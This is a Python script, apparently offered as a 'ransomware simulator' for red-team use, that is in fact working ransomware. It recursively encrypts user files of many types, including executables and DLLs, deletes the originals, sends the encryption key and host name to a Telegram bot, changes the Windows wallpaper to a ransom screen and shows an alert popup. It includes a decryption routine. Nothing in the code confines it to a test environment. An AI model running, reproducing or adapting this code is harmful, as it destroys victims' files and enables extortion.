#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
════════════════════════════════════════════════════════════════
 Ransomware Simulator - Blue-Trace Red Team
════════════════════════════════════════════════════════════════
 © 2026 Blue-Trace / Asadullah Sayeedi
 github.com/Asadullah-SaYeedi  |  DO NOT REMOVE THIS HEADER
════════════════════════════════════════════════════════════════
"""
import os, sys, random, string, socket, requests, ctypes, winsound
import tkinter as tk, tempfile
from cryptography.fernet import Fernet
from PIL import Image, ImageDraw, ImageFont

BOT_TOKEN = "YOUR_BOT_TOKEN"
CHAT_ID = "YOUR_CHAT_ID"
EXT = ".locked"
TARGETS = ('.txt','.doc','.docx','.pdf','.jpg','.png','.mp4','.mp3',
           '.xls','.xlsx','.zip','.rar','.exe','.dll')

class Ransomware:
    def __init__(self):
        self.key=None; self.cipher=None; self.files=[]
        self.vid=''.join(random.choices(string.ascii_uppercase+string.digits,k=8))
    def gen(self):
        self.key=Fernet.generate_key(); self.cipher=Fernet(self.key)
    def enc(self, fp):
        try:
            d=open(fp,'rb').read()
            open(fp+EXT,'wb').write(self.cipher.encrypt(d))
            os.remove(fp); return True
        except: return False
    def scan(self, t):
        r=[]
        for root,_,fs in os.walk(t):
            if any(x in root.lower() for x in ['windows','program files','system32']): continue
            for f in fs:
                if f.lower().endswith(TARGETS): r.append(os.path.join(root,f))
        return r
    def send(self):
        m=f"🔐 RANSOMWARE\nID: {self.vid}\nPC: {socket.gethostname()}\nFiles: {len(self.files)}\nKEY: {self.key.decode()}"
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
                json={"chat_id":CHAT_ID,"text":m},timeout=10); print("[+] Key sent")
        except:
            open(f"KEY_{self.vid}.txt",'w').write(self.key.decode()); print("[!] Saved locally")
    def wall(self):
        try:
            im=Image.new('RGB',(1920,1080),'black'); d=ImageDraw.Draw(im)
            try: ft=ImageFont.truetype("arial.ttf",60)
            except: ft=ImageFont.load_default()
            d.text((200,500),f"ENCRYPTED\nID: {self.vid}",fill='red',font=ft)
            p=os.path.join(tempfile.gettempdir(),'w.jpg'); im.save(p)
            ctypes.windll.user32.SystemParametersInfoW(20,0,p,3)
        except: pass
    def popup(self):
        try: winsound.MessageBeep(winsound.MB_ICONHAND)
        except: pass
        r=tk.Tk(); r.title("ENCRYPTED"); r.geometry("600x350"); r.configure(bg='black')
        tk.Label(r,text=f"FILES ENCRYPTED\nID: {self.vid}\nFiles: {len(self.files)}",
                 bg='black',fg='red',font=('Courier',14)).pack(expand=True)
        tk.Button(r,text="CLOSE",bg='red',fg='white',command=r.destroy).pack(pady=20)
        r.mainloop()
    def run(self,t):
        print(f"[*] ID: {self.vid}"); self.gen(); fs=self.scan(t)
        print(f"[*] {len(fs)} files")
        for fp in fs:
            if self.enc(fp): self.files.append(fp); print(f"  [+] {os.path.basename(fp)}")
        self.send(); self.wall(); self.popup(); print("[+] Done")

def dec():
    k=input("[?] Key: ").strip()
    try: c=Fernet(k.encode())
    except: print("[!] Bad key"); return
    n=0
    for root,_,fs in os.walk('.'):
        for f in fs:
            if f.endswith(EXT):
                p=os.path.join(root,f)
                try:
                    d=c.decrypt(open(p,'rb').read())
                    open(p[:-len(EXT)],'wb').write(d); os.remove(p); n+=1
                except: pass
    print(f"[+] Restored {n}")

if __name__=='__main__':
    import argparse
    p=argparse.ArgumentParser(); p.add_argument('-t','--target',default='.')
    p.add_argument('-d','--decrypt',action='store_true'); a=p.parse_args()
    dec() if a.decrypt else Ransomware().run(a.target)